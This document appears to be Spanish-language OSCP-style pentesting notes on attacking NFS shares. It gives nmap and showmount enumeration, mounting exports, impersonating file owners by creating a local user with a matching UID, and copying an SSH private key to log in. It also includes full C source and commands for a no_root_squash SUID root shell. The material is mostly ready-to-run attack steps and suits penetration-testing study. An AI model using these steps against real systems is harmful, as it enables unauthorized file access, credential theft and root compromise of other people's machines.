# NFS (111 rpcbind, 2049)

> Network File System: compartición de archivos en redes Unix/Linux. Depende de **rpcbind** (111). El riesgo está en **exports mal configurados** que permiten montar directorios sensibles y, sobre todo, en **`no_root_squash`**, que habilita una escalada a root.
> Qué buscamos: **exports accesibles**, **ficheros sensibles**, y **`no_root_squash`** para privesc.

## 🧭 Ruta rápida

1. `showmount -e $IP` → lista de exports.
2. Monta cada export y **revisa el contenido** (credenciales, claves SSH, configs).
3. ¿Ficheros por **UID**? → crea un usuario local con ese UID para leerlos.
4. ¿**`no_root_squash`**? → guárdalo: es una escalada a root (SUID) para la fase de privesc.
- **Deja NFS y pasa al siguiente si:** no puedes montar nada o el contenido no aporta.

---

## 1. Detección

```bash
nmap -p111,2049 -sV -sC $IP
nmap -p111 --script rpcinfo $IP
nmap -p111,2049 --script "nfs-ls,nfs-showmount,nfs-statfs" $IP
rpcinfo -p $IP                 # servicios RPC registrados
```

**Opciones (propias de NFS/RPC):**

| Opción | Origen | Qué hace |
|--------|--------|----------|
| `rpcinfo -p` | *port* | lista los servicios RPC y en qué puerto están registrados |
| `--script nfs-ls` | — | lista ficheros del export mediante scripts NSE |

> Los flags de nmap (`-sV`, `-sC`, `-p…`) están explicados en [../01-Enumeracion-servicios.md](../01-Enumeracion-servicios.md).

## 2. Listar exports

```bash
showmount -e $IP
# ejemplo de salida:
#   /home/backup   *
#   /srv/share     10.10.10.0/24
```

**Opción:** `showmount -e` → *exports*, muestra la lista de directorios que el servidor comparte.

`*` = cualquiera puede montar. Un rango/IP = restringido.

## 3. Montar y revisar

```bash
sudo mkdir -p /mnt/nfs
sudo mount -t nfs $IP:/<export> /mnt/nfs -o nolock
# o versión concreta:
sudo mount -t nfs -o vers=3 $IP:/<export> /mnt/nfs
ls -laR /mnt/nfs
# revisa credenciales, claves SSH, configs, backups
# desmontar:
sudo umount /mnt/nfs
```

**Opciones de `mount`:**

| Opción | Origen | Qué hace |
|--------|--------|----------|
| `-t nfs` | *type* | tipo de sistema de archivos a montar |
| `-o nolock` | *option* | sin bloqueo de ficheros (evita que el montaje falle) |
| `-o vers=3` | *version* | fuerza la versión 3 del protocolo NFS |
| `umount` | *unmount* | desmontar |

## 4. Problema de UID/GID

NFS confía en el **UID numérico** del cliente. Si un fichero pertenece al UID 1001 en el servidor, necesitas ser el UID 1001 en tu máquina para leerlo/escribirlo.

```bash
# Ver de quién es el fichero (por UID)
ls -lan /mnt/nfs
# Crear un usuario local con ese UID para acceder
sudo useradd -u 1001 victima
sudo -u victima cat /mnt/nfs/fichero_privado
# o leer una clave SSH y usarla
cp /mnt/nfs/.ssh/id_rsa .; chmod 600 id_rsa; ssh -i id_rsa user@$IP
```

**Opciones:**

| Opción | Origen | Qué hace |
|--------|--------|----------|
| `ls -lan` | *long, all, numeric* | listado largo, con ocultos y con UID/GID **numéricos** |
| `useradd -u` | *uid* | crea el usuario con ese ID numérico (NFS confía en el UID, no en el nombre) |
| `chmod 600` | *change mode* | permisos solo para el dueño (las claves SSH lo exigen) |
| `ssh -i` | *identity* | usa esa clave privada para conectar |

## 5. Escalada con `no_root_squash` (clave en OSCP)

Si un export tiene **`no_root_squash`**, tu `root` local se respeta como root en el servidor. Eso permite crear un binario **SUID** como root y ejecutarlo en la víctima para obtener una shell root.

```bash
# En tu Kali (como root), dentro del export montado:
sudo mount -t nfs $IP:/<export> /mnt/nfs -o nolock
cat > /tmp/suid.c <<'EOF'
#include <stdio.h>
#include <unistd.h>
int main(){ setuid(0); setgid(0); system("/bin/bash -p"); return 0; }
EOF
gcc /tmp/suid.c -o /mnt/nfs/suid           # lo escribes como root → dueño root
sudo chmod +s /mnt/nfs/suid                # bit SUID
# En una shell (sin privilegios) DENTRO de la víctima:
#   cd <export> ; ./suid   → shell como root
```
> Cómo saber si hay `no_root_squash`: revisa `/etc/exports` si ya tienes una shell en la máquina, o pruébalo directamente (crear el SUID y ver si conserva dueño root).

## 6. Qué llevarte

- [ ] Exports listados (`showmount -e`).
- [ ] Contenido revisado: credenciales, claves SSH, configs → `loot/`.
- [ ] ¿Ficheros por UID? → crea usuario local con ese UID.
- [ ] ¿`no_root_squash`? → vía de **escalada a root** (guárdalo para la fase de privesc).
